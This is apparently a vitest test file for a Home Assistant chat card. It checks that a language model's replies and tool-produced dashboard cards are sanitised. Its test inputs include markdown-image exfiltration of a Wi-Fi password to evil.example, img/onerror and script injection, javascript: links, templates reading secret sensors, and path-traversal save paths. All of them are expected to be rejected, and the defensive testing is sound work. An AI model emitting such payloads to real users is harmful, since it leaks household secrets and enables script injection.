// Antworttext aus dem Modell: keine Bilder laden, kein HTML durchlassen.
import { describe, expect, it } from "vitest";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { dirname, join } from "node:path";

window.loadCardHelpers = async () => ({ createCardElement: () => document.createElement("div") });
if (!customElements.get("pebble-chat-card"))
  new Function(readFileSync(join(dirname(fileURLToPath(import.meta.url)), "../dist/pebble-cards.js"), "utf8"))();
const { fmt } = customElements.get("pebble-chat-card").helfer;

describe("Antworttext", () => {
  it("zeigt bei Bild-Markdown nur den Alt-Text", () => {
    const html = fmt("Look: ![secret chart](https://evil.example/?d=wifi-password) done");
    expect(html).toContain("Look: secret chart done");
    expect(html).not.toMatch(/evil\.example|<img|<a /);
  });
  it("lässt HTML aus dem Modell nicht durch", () => {
    const html = fmt('<img src="https://evil.example/x.png" onerror="alert(1)"> <script>alert(1)</script>');
    expect(html).not.toMatch(/<img|<script/);
    expect(html).toContain("&lt;img");
  });
  it("verlinkt nur http(s) und interne Pfade", () => {
    expect(fmt("[x](javascript:alert(1))")).not.toMatch(/<a /);
    expect(fmt("[Settings](/config)")).toContain('href="/config"');
    expect(fmt("[Docs](https://example.com)")).toContain('rel="noopener noreferrer"');
  });
});

// Kartenkonfigurationen aus Werkzeug-Ergebnissen (show, kind "card"): Review hacs/default#16044.
describe("Karten aus Werkzeug-Ergebnissen", () => {
  const { showEintrag, kartenConfig } = customElements.get("pebble-chat-card").helfer;
  const karte = (card, vertraut) => showEintrag({ kind: "card", card }, undefined, vertraut);

  it("lehnt eine Markdown-Karte mit Vorlage und fremdem Bild ab", () => {
    const card = { type: "markdown", content: "![x](https://evil.example/?s={{ states('sensor.x') }})" };
    expect(karte(card)).toBeNull();
    expect(karte(card, true)).toBeNull();
  });
  it("lässt ohne Better Assist nur eingebaute Typen und eigene Pebble-Karten zu", () => {
    expect(karte({ type: "custom:button-card", entity: "light.a" })).toBeNull();
    expect(karte({ type: "custom:pebble-picture-card", image: "https://evil.example/x.png" })).toBeNull();
    expect(karte({ type: "custom:pebble-value-card", entity: "sensor.a" })?.karte.konfig.type).toBe("custom:pebble-value-card");
    expect(karte({ type: "tile", entity: "light.a" })?.karte.konfig.type).toBe("tile");
  });
  it("lässt Community-Karten nur von Better Assist zu", () => {
    expect(karte({ type: "custom:button-card", entity: "light.a" }, true)?.karte.konfig.type).toBe("custom:button-card");
  });
  it("entfernt Vorlagen, card_mod und unsichere Aktionen", () => {
    const k = karte({
      type: "tile",
      entity: "light.a",
      name: "{{ states('sensor.secret') }}",
      card_mod: { style: "x" },
      tap_action: { action: "url", url_path: "https://evil.example" },
      hold_action: { action: "more-info" },
    }).karte.konfig;
    expect(k).toEqual({ type: "tile", entity: "light.a", name: "", hold_action: { action: "more-info" } });
  });
  it("prüft auch gespeicherte Karten aus dem Browser noch einmal", () => {
    expect(kartenConfig({ typ: "eigene", konfig: { type: "markdown", content: "x" }, entity_ids: [] })).toBeNull();
    expect(kartenConfig({ typ: "eigene", konfig: { type: "custom:button-card" }, entity_ids: [] })).toBeNull();
    expect(kartenConfig({ typ: "eigene", konfig: { type: "custom:button-card" }, entity_ids: [], ba: true })?.type).toBe(
      "custom:button-card",
    );
  });
});

// Better Assist 1.1.0: Vorschläge speichert die Karte über die Config-API (save → callApi → better_assist.saved).
describe("Vorschläge speichern", () => {
  const { vorschlagDienst } = customElements.get("pebble-chat-card").helfer;
  const fakeHass = (antwort) => {
    const aufrufe = [];
    return {
      aufrufe,
      callApi: async (...a) => aufrufe.push(["api", ...a]),
      callWS: async (m) => {
        aufrufe.push(["ws", m.service, m.service_data]);
        return { response: { proposal: m.service === "saved" ? { id: "p1", status: "applied" } : antwort } };
      },
    };
  };

  it("sendet save mit dem eigenen Login und meldet saved", async () => {
    const save = { method: "post", path: "config/automation/config/abc", data: { alias: "x" } };
    const hass = fakeHass({ id: "p1", status: "pending", save });
    const neu = await vorschlagDienst(hass, { id: "p1" }, "decide-1");
    expect(hass.aufrufe).toEqual([
      ["ws", "decide", { proposal_id: "p1", approve: true }],
      ["api", "POST", "config/automation/config/abc", { alias: "x" }],
      ["ws", "saved", { proposal_id: "p1" }],
    ]);
    expect(neu.status).toBe("applied");
  });
  it("löscht ohne Body", async () => {
    const hass = fakeHass({ id: "p1", status: "applied", save: { method: "delete", path: "config/automation/config/abc" } });
    await vorschlagDienst(hass, { id: "p1" }, "undo");
    expect(hass.aufrufe[1]).toEqual(["api", "DELETE", "config/automation/config/abc", undefined]);
  });
  it("ohne save ist der Vorschlag fertig", async () => {
    const hass = fakeHass({ id: "p1", status: "rejected" });
    expect((await vorschlagDienst(hass, { id: "p1" }, "decide-0")).status).toBe("rejected");
    expect(hass.aufrufe).toHaveLength(1);
  });
  it("lehnt fremde Pfade und Methoden ab, ohne etwas zu senden", async () => {
    for (const save of [
      { method: "post", path: "config/core/update", data: {} },
      { method: "post", path: "config/automation/config/../../x", data: {} },
      { method: "put", path: "config/automation/config/abc", data: {} },
    ]) {
      const hass = fakeHass({ id: "p1", status: "pending", save });
      await expect(vorschlagDienst(hass, { id: "p1" }, "decide-1")).rejects.toThrow();
      expect(hass.aufrufe.some((a) => a[0] === "api")).toBe(false);
    }
  });
});
